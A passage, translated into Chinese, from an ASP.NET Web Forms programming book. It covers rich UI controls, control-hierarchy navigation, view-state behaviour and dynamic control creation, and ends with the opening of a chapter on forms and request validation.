            <asp:Label ID="uiLabel" Font-Bold="true" Font-Size="Larger"
                runat="server" Text="0" />
        </div>
        <div>
            <asp:Button ID="uiButton" Text="Submit (UI)"
                OnClick="ButtonClick" runat="server" />
        </div>
    </form>
</body>
</html>
```

我们使用了`Label`和`Button`这两个富 UI 控件。`Button`控件创建一个用户可点击的按钮，我们使用`Label`控件来显示按钮被点击的次数。以下是由这些新元素生成的 HTML 片段：

```
...
<div>
    UI Button presses:
    <span id="uiLabel" style="font-size:Larger;font-weight:bold;">4</span>
</div>
<div>
    <input type="submit" name="uiButton" value="Submit (UI)" id="uiButton" />
</div>
...
```

通过清单和 HTML 片段，我们可以看到富 UI 控件的一些典型特征。首先——也是最重要的一点——控件的名称与它们生成的 HTML 元素名称并不对应。`Button`控件生成一个`input`元素，而`Label`控件则创建一个`span`元素。这是我们不喜欢的富 UI 控件行为之一，我们将在题为“我们为何不喜欢富 UI 控件”的边栏中详细阐述。

其次，控件的外观和行为由常规 HTML 元素上不存在的属性来管理。例如，我们使用`Font-Bold`和`Font-Size`属性来更改`Label`控件的外观，这些属性会被转换为`span`元素上`style`属性的 CSS 属性和值。（顺便提一下，我们更倾向于在文档头部的`style`元素中定义 CSS——但这只是个人偏好，HTML 规范允许直接将 CSS 应用于元素）。

### 我们为何不喜欢富 UI 控件

我们并不反对抽象这一总体概念——事实上恰恰相反，正如我们在第 1 部分中使用 Entity Framework 所展示的那样。我们也喜欢在交付应用程序时使用抽象，例如使用 Azure 这样的云服务。在这两种情况下，我们都能专注于重要的事情——编写应用程序——而无需精心编写 SQL 语句和配置数十台服务器。

当抽象阻碍了项目目标的实现时，问题就开始了。所有抽象在某个时刻都会遇到这种情况——即使是我们喜欢的抽象也不例外。有时，Entity Framework 生成的 SQL 语句并不能完全按照你需要的方式使用你的数据库模式，或者云服务在你需要的国家/地区无法正常运行（例如，Adam 至今仍记得试图通过云服务向撒哈拉以南非洲地区交付应用程序的惨痛经历）。当抽象成为障碍时，你必须将其搁置一旁，开始直接使用底层技术，无论是数据库还是数据中心。

富 UI 控件的初衷是让开发者在几乎不了解 HTML 或 HTTP 的情况下创建应用程序。在 ASP.NET 刚出现时，这可能是一个合理的目标，但 Web 应用程序已经变得如此复杂，以至于它们所代表的抽象现在反而阻碍了优秀项目的创建。Web 开发者需要了解 HTML 和 CSS 的工作原理，以应对浏览器功能的碎片化、HTML5 的出现、功能强大但变化无常的移动设备，以及对客户端 JavaScript 日益增长的重视。你可以使用富 UI 控件在几小时内构建一个 Web 应用程序——这可能会带来很好的体验——但接下来的一年里，你都将花在追踪错误、添加小修补以支持新浏览器版本以及解决 CSS 和 HTML5 实现问题上。

因此，我们不喜欢富 UI 控件，因为它们试图向开发者隐藏 Web 应用程序的本质——这种模式除了最简单的项目外，其他情况下效果都不太好。当然，我们仍然会向你展示它们的工作原理，但我们也会解释我们认为更符合现代 Web 应用程序技术的替代方法。

第三个特征——也是造成最多困惑和许多问题的原因——是我们使用属性来指定方法的名称，这些方法将在用户与控件生成的 HTML 元素交互时被调用来处理事件。以`Button`控件为例，我们使用`OnClick`属性来指定应调用`ButtonClick`方法来处理`Click`事件。作为模拟桌面 UI 开发的一部分，富 UI 控件实现了事件，用于隐藏 HTTP 提供的无状态请求模型。你可以在清单 29-12 中看到我们如何实现`ButtonClick`方法，该清单展示了我们对`Default.aspx.cs`代码隐藏文件所做的更改，以支持富 UI 控件。

***清单 29-12***. 向`Default.aspx.cs`文件添加对富 UI 控件的支持

```
using System;

namespace WorkingWithControls {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            int countVal = (int)(Session["counter"] ?? 0);
            if (IsPostBack) {
                Session["counter"] = ++countVal;
            }
            counter.InnerText = countVal.ToString();
        }

        protected void ButtonClick(object src, EventArgs args) {
            int count = (int)(Session["ui_counter"] ?? 0);
            Session["ui_counter"] = ++count;
            uiLabel.Text = count.
```



`ToString();`  
`}`  
`}`  
`}`  

当 `input` 元素被点击时（`Button` 控件生成的 `input` 元素类型为 Submit，浏览器会将其渲染为可点击按钮），会调用 `ButtonClick` 方法。该点击检测采用与我们自定义控件相同的技术，但检测过程已在 `Button` 控件内部完成。我们只需在将 `Button` 控件添加到 `ASPX` 文件时注册 `Click` 事件，并在方法中处理该事件即可。启动应用程序并请求 `Default.aspx` Web 窗体，即可看到添加丰富 UI 控件的效果，如图 29-5 所示。

![9781430242543_Fig29-05.jpg](img/9781430242543_Fig29-05.jpg)

图 29-5. 使用丰富 UI 控件

![image](img/sq.jpg) **提示** 大多数丰富 UI 控件都派生自 `WebControl` 类，因为它们被编写为服务器控件——但任何控件都可以通过遵循一组约定来隐藏底层 HTML 和 HTTP 的细节，从而成为丰富 UI 控件。我们将在第 38 章中更详细地解释这一点。

### 使用控件层次结构

Web 窗体中的控件按照 `ASPX` 文件包含的 HTML 元素结构（以及使用用户控件时的嵌套子控件）自然排列成层次结构。作为所有控件和 `Page` 类的基类，`Control` 类定义了许多方法和属性，我们可以利用这些方法和属性来探索和操作 Web 窗体及其包含的控件。在接下来的章节中，我们将展示一些使用控件层次结构的最常见方法。

#### 导航控件层次结构

对于任何层次结构，我们首先要做的就是导航并探索其结构。我们可以使用 `Control` 类定义的属性和方法来实现这一点，这些属性和方法已在表 29-6 中描述。

**表 29-6.** `Control` 类定义的导航属性和方法

| 成员类型 | 描述 |
| --- | --- |
| `Controls` | 返回当前控件或 `Page` 中包含的子 `Control` 对象的集合。该集合不是强类型的，这意味着如果要将其与 `foreach` 和其他强类型 C# 功能一起使用，则需要使用 LINQ 的 `Cast` 方法——请参见后续示例。 |
| `Page` | 返回包含该 `Control` 的 `Page` 对象。 |
| `Parent` | 返回父级 `Control` 或 `Page`。 |
| `FindControl(id)` | 根据 ID 定位 `Control`。有关控件 ID 工作原理的详细信息，请参见第 31 章。 |

首先，我们创建了一个名为 `ControlUtils.cs` 的新类文件，其内容如清单 29-13 所示。（我们本可以将此代码定义在代码隐藏文件中，但希望在多个地方使用它，因此创建一个共享类更合理。）

**清单 29-13.** `ControlUtils.cs` 文件的内容

```
using System.Diagnostics;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace WorkingWithControls
{
    public class ControlUtils {
        public static void EnumerateControls(Control target, bool ignoreLiteral = false){
            foreach (Control c in target.Controls.Cast<Control>()) {
                if (!(c is LiteralControl) || !ignoreLiteral) {
                    Debug.WriteLine(string
                        .Format("Control ID: {0}, Type: {1}, Parent: {2}",
                        c.ID, c.GetType().Name, target.ID));
                    if (c.Controls.Count > 0) {
                        EnumerateControls(c, ignoreLiteral);
                    }
                }
            }
        }
    }
}
```

`ControlUtils` 类包含一个名为 `EnumerateControls` 的静态方法，该方法将控件及其所有子控件的信息写入 Visual Studio 的 `Output` 窗口。该方法是递归的，因此我们可以从任何控件开始查看层次结构中的所有元素。对于每个控件，我们显示其 ID、类型及其父级的 ID。为了测试 `EnumerateControls` 方法，我们在 `TripleButtonControl.ascx.cs` 代码隐藏文件中定义的 `Page_Load` 方法中添加了一个调用，如清单 29-14 所示。

**清单 29-14.** 枚举 `TripleButtonControl.ascx.cs` 文件中的控件

```
...
protected void Page_Load(object sender, EventArgs e) {
    int index;
    if (IsPostBack && int.TryParse(Request.Form["button"], out index)) {
        GetClickCounts()[index].Count++;
    }
    ControlUtils.EnumerateControls(this);
}
...
```

我们可以通过启动应用程序并请求 `Default.aspx` Web 窗体来枚举 `TripleButtonControl` 控件的内容。该控件将被实例化，并调用 `Page_Load` 方法，该方法进而调用 `ControlUtils.EnumerateControls` 方法。以下是在 `Output` 窗口中看到的结果：

```
Control ID: tripleControl$ctl02, Type: LiteralControl, Parent: tripleControl
Control ID: tripleControl$ctl00, Type: Repeater, Parent: tripleControl
Control ID: tripleControl$ctl03, Type: LiteralControl, Parent: tripleControl
Control ID: tripleControl$ctl01, Type: Repeater, Parent: tripleControl
Control ID: tripleControl$ctl04, Type: LiteralControl, Parent: tripleControl
```

![image](img/sq.jpg) **提示** 如果你将标记复制粘贴到 `TripleButtonControl.ascx` 文件中，可能会看到略有不同的结果——这是因为 Visual Studio 会自动为定义控件的元素添加 `ID` 属性。

我们添加到 `TripleButtonControl.ascx` 文件中的控件是用户控件的子控件，因此没有真正的层次结构可看——但我们展示这些结果是因为这里显示的控件数量可能比你从 `TripleButtonControl.ascx` 中预期的要多。结果中显示的额外控件是 `LiteralControl` 类的实例，该类用于表示文本以及未应用 `runat` 属性的元素。我们看到这些 `LiteralControl` 实例的原因是，我们的 `EnumerateControls` 方法正在导航从 `ASCX` 文件动态生成的类的层次结构，正如我们在第 12 章中所示，该类通过使用 `LiteralControl` 包装静态内容区域来处理这些区域。

在实际项目中，我们很少对 `LiteralControl` 感兴趣，因为它用于包含静态内容——任何我们想要操作的 HTML 元素都具有 `runat` 属性，并且我们将任何文本放入服务器端元素（如 `span` 或 `label`）中。因此，我们为 `EnumerateControls` 方法添加了一个可选参数，允许我们在控件层次结构中发现 `LiteralControl` 对象时忽略它们。

在清单 29-15 中，你可以看到我们如何在 `Default.aspx` 文件的 `Page_Load` 中添加了对 `EnumerateControls` 方法的调用，并使用可选参数，以便结果中不显示 `LiteralControl` 实例。

![image](img/sq.jpg) **提示** 你需要注释掉我们在 `TripleButtonControl.ascx.cs` 文件中添加的语句；否则，结果将包含某些控件的两次详细信息。

**清单 29-15.** 枚举 `Default.aspx` 中的控件层次结构



```cs
using System;
namespace WorkingWithControls {
    public partial class Default : System.Web.UI.Page {
        protected void Page_Load(object sender, EventArgs e) {
            int countVal = (int)(Session["counter"] ?? 0);
            if (IsPostBack) {
                Session["counter"] = ++countVal;
            }
            counter.InnerText = countVal.ToString();
            ControlUtils.EnumerateControls(this, true);
        }

        protected void ButtonClick(object src, EventArgs args) {
            int count = (int)(Session["ui_counter"] ?? 0);
            Session["ui_counter"] = ++count;
            uiLabel.Text = count.ToString();
        }
    }
}
```

如果启动应用程序，你将看到以下结果：

```
Control ID: ctl00, Type: HtmlHead, Parent: __Page
Control ID: ctl01, Type: HtmlTitle, Parent: ctl00
Control ID: form1, Type: HtmlForm, Parent: __Page
Control ID: counter, Type: HtmlGenericControl, Parent: form1
Control ID: userControl, Type: buttoncountusercontrol_ascx, Parent: form1
Control ID: userControl_counter, Type: HtmlGenericControl, Parent: userControl
Control ID: serverControl, Type: ButtonCounterServerControl, Parent: form1
Control ID: tripleControl, Type: triplebuttoncontrol_ascx, Parent: form1
Control ID: tripleControl$ctl00, Type: Repeater, Parent: tripleControl
Control ID: tripleControl$ctl01, Type: Repeater, Parent: tripleControl
Control ID: uiLabel, Type: Label, Parent: form1
Control ID: uiButton, Type: Button, Parent: form1
```

我们添加了缩进以强调控件层次结构，并使其清晰对应我们添加到 `Default.aspx` Web 窗体中的控件及其包含的子控件。显示的部分控件是 Visual Studio 在创建新 Web 窗体时配置的服务器端 HTML 元素，包括 `HtmlHead` 元素。我们在第 33 章中详细描述了这些元素。

### 在层次结构中定位和操作控件

查看控件层次结构的细节可能很有趣，但在实际项目中，你通常希望定位特定控件以便对其进行操作。例如，我们更新了 `ControlUtils.cs` 类文件，如清单 29-16 所示，添加了一个方法，用于定位层次结构中的所有 `Button` 控件，并为 `Click` 事件注册一个新的事件处理方法。

***清单 29-16***。在 ControlUtils.cs 文件中为 Button 控件添加事件处理程序

```cs
using System.Diagnostics;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace WorkingWithControls {
    public class ControlUtils {
        public static void EnumerateControls(Control target, bool ignoreLiteral = false){
            foreach (Control c in target.Controls.Cast<Control>()) {
                if (!(c is LiteralControl) || !ignoreLiteral) {
                    Debug.WriteLine(string
                        .Format("Control ID: {0}, Type: {1}, Parent: {2}",
                        c.ID, c.GetType().Name, target.ID));
                    if (c.Controls.Count > 0) {
                        EnumerateControls(c, ignoreLiteral);
                    }
                }
            }
        }

        public static void AddButtonClickHandlers(Control target) {
            foreach (Control c in target.Controls.Cast<Control>()) {
                if (c is Button) {
                    Button b = c as Button;
                    b.Text += " (+)";
                    b.Click += (src, args) => {
                        Debug.WriteLine("Button Clicked: " + b.Text);
                    };
                } else if (c.Controls.Count > 0) {
                    AddButtonClickHandlers(c);
                }
            }
        }
    }
}
```

`Button` 控件定义了一个 `Click` 事件，这正是我们在本章前面 `Default.aspx` 文件中通过 `OnClick` 属性配置的内容。当我们以编程方式处理控件时，`Click` 作为标准的 C# 事件公开。我们使用 lambda 表达式创建了一个简单的事件处理程序，该表达式向 Visual Studio 的 `Output` 窗口写入一条消息。我们还使用 `Text` 属性在 `Button` 显示的文本中添加了一个加号，以显示哪些控件拥有新的事件处理程序（同时因为我们想演示一个稍后描述的奇怪效果）。我们更新了 `Default.aspx.cs` 文件中的 `Page_Load` 方法，以调用 `AddButtonClickHandlers` 方法，如清单 29-17 所示。

***清单 29-17***。从 Default.aspx.cs 文件中调用 AddButtonClickHandlers 方法

```cs
...
protected void Page_Load(object sender, EventArgs e) {
    int countVal = (int)(Session["counter"] ?? 0);
    if (IsPostBack) {
        Session["counter"] = ++countVal;
    }
    counter.InnerText = countVal.ToString();
    //ControlUtils.EnumerateControls(this, true);
    ControlUtils.AddButtonClickHandlers(this);
}
...
```

层次结构中只有一个 `Button` 控件，但我们的新方法在启动应用程序时定位了它并添加了事件处理程序，如图 29-6 所示。

![9781430242543_Fig29-06.jpg](img/9781430242543_Fig29-06.jpg)

图 29-6。向 Button 控件添加事件处理程序

如果你点击该按钮，表单将回发到服务器，这会触发 `Button.Click` 事件并调用我们的事件处理程序。但是——这就是我们想向你展示的奇怪效果——`Output` 窗口中显示的消息如下，带有一个额外的加号：

```
Button Clicked: Submit (UI) (+) (+)
```

不仅仅是消息出现了意外的加号——`Button` 控件生成的 `input` 元素的 `value` 属性也更新了一个额外的符号，如图 29-7 所示。

![9781430242543_Fig29-07.jpg](img/9781430242543_Fig29-07.jpg)

图 29-7。按钮中显示的额外字符

每次点击按钮时，`input` 元素都会再添加一个加号，并且这也会反映在写入 `Output` 窗口的消息中。这种意外的变化是大多数 ASP.NET 开发人员在首次开始使用丰富 UI 控件时都会遇到的问题，要解释为什么会发生这种情况，需要了解丰富 UI 控件如何尝试重现桌面开发体验。

### 理解按钮标签重复问题

首次使用丰富 UI 控件时，遇到意外结果是很常见的，问题的原因通常是使用了*视图状态*，我们在第 18 章中介绍了视图状态，并在第 32 章中详细回顾了它。

`Button` 控件与所有控件一样，遵循 ASP.NET 请求和页面生命周期（我们在第 12 章和第 16 章中描述过），这意味着每次请求包含该按钮的 Web 窗体时，都会创建一个新的 `Button` 类实例。新的 `Button` 对象使用我们在将 `Button` 添加到 Web 窗体或用户控件的元素中指定的属性进行配置——在我们的示例中，这意味着 `Text` 属性设置 `Button` 控件生成的 HTML `input` 元素显示的消息，而 `OnClick` 属性为 `Click` 事件设置处理程序方法。



这对 Web 应用程序来说完全合理，因为 HTTP 请求是无状态的——我们会在请求到达时创建并配置处理该请求所需的对象。但这意味着，我们通过 `Button` 控件的属性和方法对其所做的任何更改，在下次将 `form` 提交回应用程序时都会丢失，因为新的 `Button` 会恢复为由 `Text` 和 `OnClick` 属性指定的配置。

这与桌面开发中的模型不同，在桌面开发中，`Button` 对象在整个应用程序生命周期内都存在，并且更改会持续到应用程序进程结束。`Button` 控件与所有丰富的 UI 控件一样，试图重现桌面开发的体验，这意味着它试图通过跨无状态 HTTP 请求模拟有状态的 `Button`：在生成响应时存储我们所做的任何更改，并在收到下一个请求时自动应用这些更改。

我们对 `Button` 控件（以及其他丰富的 UI 控件）所做的更改会使用视图状态进行存储，并在用户提交表单时用于配置 `Button`。这意味着，我们并不是在 `Default.aspx` 文件中使用 `Text` 属性的值所设置的消息后追加加号，而是在生成要发送给客户端的响应时，向 `Text` 属性返回的值追加加号。该值作为视图状态存储，并在表单提交时恢复——这就是为什么每次点击 `button` 元素时，我们都会多得到一个加号。

我们*没有*得到的是写入 Visual Studio `Output` 窗口的两条事件处理消息。这是因为视图状态仅用于选定的配置属性——而 `Click` 事件的事件处理程序集并不包含在内。尝试在视图状态中包含事件处理程序的详细信息会很复杂，但正是这种不一致性使得视图数据处理起来很困难，我们将在第 32 章中进一步解释。

要解决本章中的问题，我们需要阻止 `Button` 控件使用视图状态，方法是在 `Default.aspx` 文件中声明 `Button` 控件时，将 `ViewStateMode` 属性设置为 `Disabled`，如清单 29-18 所示。

**清单 29-18**：在 Default.aspx 文件中禁用 Button 控件的视图状态

```
...
<asp:Button ID="uiButton" Text="Submit (UI)" OnClick="ButtonClick" runat="server"
    ViewStateMode="Disabled"/>
...
```

此设置意味着，我们对 `Button` 控件所做的任何更改在生成响应后都会被丢弃——这会导致在下次提交表单时，`Button` 状态重置为 `Default.aspx` 文件中属性指定的配置。当我们在 `ControlUtils.AddButtonClickHandlers` 方法中向 `Text` 属性的值追加加号时，我们追加到的是 `Text` 属性定义的值，从而防止了加号字符的累积。

### 以编程方式添加控件

本章中的所有示例都是以*声明方式*将控件添加到 Web 表单中的，这意味着我们向 `Default.aspx` 文件添加了元素。这是应用控件最常见的方式，但当你直到运行时才知道需要哪些控件时，这种方式就无济于事了。当你希望根据用户角色显示不同的控件（如第 26 章所述），或者从数据库加载配置信息时（当我们提供对订阅服务的访问权限时，经常需要这样做，其中某些用户不应该知道某些服务的存在——例如，在银行和保险业中），就可能出现这种情况。

在这些情况下，我们可以以编程方式实例化控件，使用控件类定义的属性和方法对其进行配置，并动态地将它们添加到层次结构中。为了演示其工作原理，我们向项目添加了一个名为 `Colors.aspx` 的 Web 表单，如清单 29-19 所示。

**清单 29-19**：Colors.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Colors.aspx.cs" Inherits="WorkingWithControls.Colors" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        #buttonTarget > input {margin: 10px 5px 0 0;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div id="buttonTarget" runat="server"></div>
    </form>
</body>
</html>
```

此 Web 表单中的关键元素是 `id` 为 `buttonTarget` 的服务器端 `div` 元素。我们使用此元素作为容器，在其中动态插入 `Button` 控件。你可以在清单 29-20 中看到我们是如何做到这一点的，该清单显示了 `Colors.aspx.cs` 代码隐藏文件的内容。我们使用的是 `Button` 控件，但此技术适用于任何控件。

**清单 29-20**：Colors.aspx.cs 代码隐藏文件的内容

```
using System;
using System.Web.UI.HtmlControls;
using System.Web.UI.WebControls;

namespace WorkingWithControls {
    public partial class Colors : System.Web.UI.Page {
        private string[] colors = { "Red", "Green", "Blue" };

        protected void Page_Load(object sender, EventArgs e) {
            HtmlGenericControl div = FindControl("buttonTarget") as HtmlGenericControl;
            foreach (string text in colors) {
                Button b = new Button();
                b.Text = text;
                b.EnableViewState = false;
                div.Controls.Add(b);
            }
            ControlUtils.AddButtonClickHandlers(this);
        }
    }
}
```

首先，我们使用 `FindControl` 方法定位 `buttonTarget` 元素。我们本可以使用为 Web 表单生成的 `partial` 类中动态创建的字段，但我们想在此示例中使用此方法——我们将在第 31 章中解释如何为控件生成 ID 值时，再回到此方法。调用 `FindControl` 方法后，我们得到了一个表示 `div` 元素的 `HtmlGenericControl` 类的实例。

我们定义了一个包含三个字符串值的数组，用于模拟动态数据，并使用 `foreach` 循环枚举这些值，以便为每个值创建一个 `Button` 对象。我们使用 `Button` 类定义的属性来设置 `Button` 显示的文本并禁用视图状态——这些属性对应于以声明方式创建 `Button` 时执行相同任务的属性。

![image](img/sq.jpg) **提示** 创建用户控件时，不能使用编程技术将控件添加到包含代码块的父控件中。

创建并配置好 `Button` 后，我们通过调用服务器端 `div` 元素的 `Controls` 属性返回的集合上的 `Add` 方法，将其添加到控件层次结构中。`Controls` 属性返回一个 `System.Web.UI.ControlCollection` 对象，该对象定义了许多可用于管理子控件（即，由另一个控件或 `Page` 包含的控件）的属性和方法，如表 29-7 所述。

![image](img/sq.jpg) **提示** 此技术适用于由单个类组成的服务器控件。在第 31 章中，我们将向你展示一种适用于用户控件的补充技术。

**表 29-7**。



### `ControlCollection` 类定义的属性和方法

| 名称 | 描述 |
| --- | --- |
| `Count` | 返回子控件的数量。 |
| `Add(control)` | 将子控件添加到集合的末尾。 |
| `AddAt(index, control)` | 在指定索引处将子控件添加到集合中。 |
| `Clear()` | 移除所有子控件。 |
| `Contains(control)` | 如果集合中包含指定的控件，则返回 `true`。 |
| `Remove(control)` | 移除指定的子控件。 |
| `RemoveAt(index)` | 移除指定索引处的子控件。 |

除了这些成员之外，`ControlCollection` 类还支持一个索引器，可用于获取（但不能设置）特定索引处的控件：例如 `div.Controls[2]`。在清单中，我们使用了 `Add` 方法将每个新的 `Button` 控件追加到服务器端的 `div` 元素中。一旦我们创建了所有按钮并将其添加到控件层次结构中，我们就调用之前创建的 `ControlUtils.AddButtonClickHandlers` 方法——该方法将定位我们创建的所有 `Button` 控件，并为 `Click` 事件添加一个处理程序。（我们本可以在创建 `Button` 控件时设置事件处理程序，但我们想演示的是，一旦将控件添加到父元素的 `ControlCollection` 中，它们就会立即成为层次结构的一部分。）

其效果是，我们在运行时响应 `Page` 生命周期事件来创建 `Button` 控件，而不是在设计时使用声明性元素。启动应用程序并请求 `/Colors.aspx` Web 表单以查看效果，如图 29-8 所示。

![9781430242543_Fig29-08.jpg](img/9781430242543_Fig29-08.jpg)

图 29-8. 动态创建 `Button` 控件

您可以看到浏览器中显示的每个 `button` 元素都有一个加号，这表明我们的 `ControlUtils` 代码已添加了一个事件处理程序。如果您单击其中一个 `button` 元素，表单将回发到服务器，您将在 Visual Studio `Output` 窗口中看到一条消息。

### 综合运用

为了结束本章，我们将向您展示一种不同的动态创建控件的技术。在最后一个示例中，我们向您展示了如何完全通过代码来实现，因为理解控件只是用于生成 HTML 片段的类这一点非常重要。

纯粹用代码创建控件的问题在于，当您稍后回过头来看这些语句时，可能很难弄清楚发生了什么——正如您将在本书的这一部分中学到的，有些非常复杂的控件需要大量的配置，而我们发现更自然的方法是使用更依赖声明性元素的方式。

![image](img/sq.jpg) **提示** 此示例依赖于数据控件和数据绑定的功能，我们将在第 35、36 和 37 章中对此进行解释。您可能希望在阅读完这些章节后返回此示例。

为了演示这种技术，我们创建了一个名为 `RepeaterButtons.aspx` 的 Web 表单，您可以在清单 29-21 中看到其内容。

***清单 29-21***. `RepeaterButtons.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="RepeaterButtons.aspx.cs"
    Inherits="WorkingWithControls.RepeaterButtons" %>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head id="Head1" runat="server">
    <title></title>
    <style>
        #buttonTarget > input {margin: 10px 5px 0 0;}
        #selectedValue { margin-top: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div id="buttonTarget" runat="server">
            <asp:Repeater ItemType="System.String" SelectMethod="GetButtonDetails"
                    OnItemCommand="HandleClick" runat="server">
                <ItemTemplate>
                    <asp:Button Text="<%# Item %>" runat="server"/>
                </ItemTemplate>
            </asp:Repeater>
        </div>
        <div id="selectedValue" runat="server"></div>
    </form>
</body>
</html>
```

我们如此喜欢 `Repeater` 控件的一个原因是，它可以用来生成任何类型的元素，包括定义控件的元素。事实上，正如您将看到的，`Repeater` 控件有一些特殊功能，可以解决使用一个控件生成另一个控件实例时出现的一些问题——我们稍后将回到这些功能。

我们配置了 `Repeater` 控件，使其从 `GetButtonDetails` 代码隐藏方法获取数据项，并使用 `ItemType` 属性指定该方法将返回一个 `string` 值序列。`ItemTemplate` 元素定义了 `Repeater` 将为每个数据值生成的内容；您可以看到我们定义了一个 `Button`，并使用数据绑定代码块来设置 `Text` 属性的值。

![image](img/sq.jpg) **提示** 此技术仅在您在设计时知道需要创建哪种控件，但直到运行时才知道需要创建多少个或如何配置每个控件时才适用。如果您不知道需要哪种控件，那么您需要使用上一节中所示的纯代码方法。

您可以在清单 29-22 中看到代码隐藏文件，并且您会注意到代码比上一个示例简单得多，因为生成 `Button` 控件的所有复杂性都由 `Repeater` 控件处理。

***清单 29-22***. `RepeaterButtons.aspx.cs` 文件的内容

```
using System.Collections.Generic;
using System.Web.UI.WebControls;

namespace WorkingWithControls {
    public partial class RepeaterButtons : System.Web.UI.Page {
        private string[] colors = { "Red", "Green", "Blue" };

        public IEnumerable<string> GetButtonDetails() {
            return colors;
        }

        public void HandleClick(object src, RepeaterCommandEventArgs args) {
            selectedValue.InnerHtml = string.Format("The {0} button was clicked",
                ((Button)args.CommandSource).Text);
        }
    }
}
```

我们定义了相同的字符串值集以在 `Button` 控件中显示，并且我们只是从 `Repeater` 控件调用的 `GetButtonDetails` 方法返回该数组以获取数据项。`HandleClick` 方法是一个事件处理程序，我们希望当 `Button` 控件生成的任何元素被单击时调用它。

这就是我们介绍专门用于生成控件的 `Repeater` 功能的地方。出于我们在第 38 章中解释的原因，当您动态生成控件时，无法为控件事件设置处理程序。为了解决这个问题，`Repeater` 控件定义了 `ItemCommand` 事件，当它生成的任何控件被单击时，该事件就会被触发。

当我们在 `RepeaterColors.aspx` Web 表单中设置 `Repeater` 控件时，我们指定了 `HandleClick` 方法的名称作为 `OnItemCommand` 属性的值，如清单 29-21 所示。这巧妙地绕过了处理动态生成控件事件的问题，并允许我们通过更改服务器端 `div` 元素（其 `id` 属性为 `selectedValue`）的值来响应单击。要查看效果，请启动应用程序，请求 `RepeaterColors.aspx` Web 表单，然后单击浏览器显示的 `button` 元素，如图 29-9 所示。

![9781430242543_Fig29-09.jpg](img/9781430242543_Fig29-09.jpg)

图 29-9.



### 使用 Repeater 控件创建 Button 控件

我们喜欢这种方法，因为相比纯代码方式，我们发现控件的声明式使用更易于管理——但这属于个人偏好。使用一种控件生成另一种控件并非没有缺陷，我们将在后续章节中介绍其他有助于解决这些问题的功能。

### 移除富 UI 控件

我们在本章开头提到，会尝试引导您避免使用富 UI 控件，转而采用与支撑 Web 应用程序的 HTML 和 HTTP 更直接关联的方法。为此，我们创建了一个名为 `HtmlRepeaterButtons.aspx` 的 Web 窗体，其内容见清单 29-23。我们的目标是在不使用 `Button` 控件的情况下，重现上一个示例的行为。

***清单 29-23***. `HtmlRepeaterButtons.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="HtmlRepeaterButtons.aspx.cs"
    Inherits="WorkingWithControls.HtmlRepeaterButtons" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        #buttonTarget > input {margin: 10px 5px 0 0;}
        #selectedValue { margin-top: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div id="buttonTarget" runat="server">
            <asp:Repeater ItemType="System.String" SelectMethod="GetButtonDetails"
                    runat="server">
                <ItemTemplate>
                    <input type="submit" name="action" value="<%# Item %>" />
                </ItemTemplate>
            </asp:Repeater>
        </div>
        <div id="selectedValue" runat="server"></div>
    </form>
</body>
</html>
```

这本质上与我们在上一个示例中使用的标记相同，但我们生成的是标准 HTML `input` 元素，而非 `Button` 控件。我们无需担心控件事件的变通方法，但*确实*需要负责在表单提交时处理请求，并判断哪个 `input` 元素被点击。我们在 `HtmlRepeaterButtons.aspx.cs` 代码隐藏文件中完成此操作，如清单 29-24 所示。

***清单 29-24***. `HtmlRepeaterButtons.aspx.cs` 文件的内容

```
using System;
using System.Collections.Generic;

namespace WorkingWithControls {
    public partial class HtmlRepeaterButtons : System.Web.UI.Page {
        private string[] colors = { "Red", "Green", "Blue" };

        protected void Page_Load(object src, EventArgs args) {
            if (IsPostBack && Request.Form["action"] != null) {
                selectedValue.InnerText = string.Format("The {0} button was clicked",
                    Request.Form["action"]);
            }
        }

        public IEnumerable<string> GetButtonDetails() {
            return colors;
        }
    }
}
```

我们使用 `Request.Form` 集合来判断哪个 `input` 元素被点击，以便更新服务器端 `div` 元素的内容，这与之前的方法相同。这种方法可能看起来差别不大，但它更简单，并且与 Web 窗体生成的 HTML 直接耦合。我们建议在使用富 UI 控件之前，先考虑其他替代方法——总会有更直接的方法，而且通常所需的工作量并不比富 UI 技术多。

### 总结

在本章中，我们向您展示了可在 ASP.NET Framework 中使用的不同类型控件的示例，以及如何管理这些控件。我们这样做是为了让您对控件的工作原理有一个高层次的了解，以便在后续章节中深入探讨细节。在第 30 章中，我们将探讨 ASP.NET 如何处理 `form` 元素以及如何验证请求。

# 第 30 章

![image](img/frontdot.jpg)

## 表单与请求验证

HTML `form` 元素是大多数 Web 应用程序的核心，因为它们提供了用户提交数据和更改应用程序状态的手段。表单数据可以通过 HTML `form` 元素或 Ajax 请求（我们在第 4 部分中描述）提交。在本章中，我们将探讨 ASP.NET 如何处理 `form` 元素，以及如何验证用户提交的数据以确保其不会破坏应用程序——这一过程称为*请求验证*。尽管我们专注于标准的非 Ajax 表单提交方式，但本章的大部分内容同样适用于 Ajax 请求。

### 准备示例项目

在本章中，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 模板创建了一个名为 `WorkingWithForms` 的项目。我们添加了一个名为 `Default.aspx` 的新 Web 窗体，其内容见清单 30-1。

***清单 30-1***. `Default.aspx` Web 窗体的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithForms.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <button type="submit" name="action" value="click">Click Me</button>
        <span id="result" runat="server"></span>
    </form>
</body>
</html>
```

